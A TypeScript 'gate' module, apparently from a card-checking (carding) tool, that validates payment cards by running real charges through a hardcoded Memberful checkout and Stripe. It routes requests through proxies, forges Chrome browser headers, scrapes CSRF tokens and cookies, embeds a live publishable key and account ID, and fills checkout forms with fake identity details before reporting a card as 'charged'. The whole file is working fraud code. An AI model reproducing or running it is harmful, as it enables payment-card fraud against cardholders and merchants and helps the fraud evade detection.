import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const site = "https://dudeperfect.memberful.com";
const planId = 148138;
const publishableKey =
  "pk_live_40XD9qyFqJfGa3bGgCdzBTAsn8BxREFrpH3elFMkwBkgiczKTs53Us0csIBAOXJvkkHn5HQiCfao0QkY45j5fgjMp00OpYkdAO4";
const stripeAccount = "acct_1QBMQgABHU5oAHdP";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "none",
    "sec-fetch-user": "?1",
    "upgrade-insecure-requests": "1",
    "user-agent": userAgent,
    ...extra,
  };
}

function stripeHeaders(): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded",
    origin: "https://js.stripe.com",
    pragma: "no-cache",
    referer: "https://js.stripe.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
  };
}

function cookieHeader(headers: Headers): string {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  return values
    .map((value) => value.split(";")[0]?.trim())
    .filter((pair): pair is string => Boolean(pair))
    .join("; ");
}

function extractCsrf(html: string): string | undefined {
  return (
    html.match(/name="csrf-token"\s+content="([^"]+)"/)?.[1] ??
    html.match(/csrf-token["']?\s*[:=]\s*["']([^"']+)["']/)?.[1]
  );
}

export const gate: GateModule = {
  command: "st2",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const pageResponse = await proxiedFetch(
        `${site}/checkout?plan=${planId}&return_to=google.com`,
        { headers: browserHeaders(), redirect: "follow" },
      );
      const pageHtml = await pageResponse.text();
      const csrf = extractCsrf(pageHtml);
      const cookies = cookieHeader(pageResponse.headers);

      const form = new URLSearchParams();
      form.set("type", "card");
      form.set("billing_details[address][country]", "IN");
      form.set("billing_details[address][postal_code]", "10090");
      form.set("card[number]", card.number);
      form.set("card[cvc]", card.cvv);
      form.set("card[exp_month]", String(card.month).padStart(2, "0"));
      form.set("card[exp_year]", String(card.year).slice(-2));
      form.set("guid", "NA");
      form.set("muid", "NA");
      form.set("sid", "NA");
      form.set(
        "payment_user_agent",
        "stripe.js/b6a2d78e3a; stripe-js-v3/b6a2d78e3a; card-element",
      );
      form.set("referrer", site);
      form.set("key", publishableKey);
      form.set("_stripe_account", stripeAccount);

      const paymentMethodResponse = await proxiedFetch(
        "https://api.stripe.com/v1/payment_methods",
        {
          method: "POST",
          headers: stripeHeaders(),
          body: form.toString(),
        },
      );
      const paymentMethodText = await paymentMethodResponse.text();
      let paymentMethodPayload: unknown;
      try {
        paymentMethodPayload = JSON.parse(paymentMethodText) as unknown;
      } catch {
        return responses.error("Invalid payment method response");
      }
      const paymentMethodId =
        paymentMethodPayload && typeof paymentMethodPayload === "object"
          ? (paymentMethodPayload as Record<string, unknown>).id
          : undefined;
      if (typeof paymentMethodId !== "string" || !paymentMethodId) {
        return classifyPayload(paymentMethodPayload);
      }

      const checkoutHeaders: Record<string, string> = {
        accept: "application/json",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "content-type": "application/json",
        origin: site,
        pragma: "no-cache",
        referer: `${site}/checkout?plan=${planId}&return_to=google.com`,
        "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": userAgent,
      };
      if (cookies) {
        checkoutHeaders.cookie = cookies;
      }
      if (csrf) {
        checkoutHeaders["x-csrf-token"] = csrf;
      }

      const checkoutResponse = await proxiedFetch(`${site}/checkout`, {
        method: "POST",
        headers: checkoutHeaders,
        body: JSON.stringify({
          checkout: {
            plan_id: planId,
            email: "darkcheck@indigobook.com",
            full_name: "royo almo",
            phone_number: null,
            tracking_params: {},
            country: "IN",
            street: "hdh dkjf",
            city: "enw york",
            postal_code: "10081",
            state: "NY",
          },
          price_cents: null,
          challenge_count: 0,
          payment_session: {
            use_saved_card: false,
            payment_method_id: paymentMethodId,
          },
        }),
      });
      const checkoutText = await checkoutResponse.text();
      let checkoutPayload: unknown;
      try {
        checkoutPayload = JSON.parse(checkoutText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      if (checkoutResponse.status === 200) {
        const record =
          checkoutPayload && typeof checkoutPayload === "object"
            ? (checkoutPayload as Record<string, unknown>)
            : {};
        if (typeof record.redirect_to === "string" && record.redirect_to) {
          return responses.charged();
        }
        return classifyPayload(checkoutPayload);
      }

      return classifyPayload(checkoutPayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
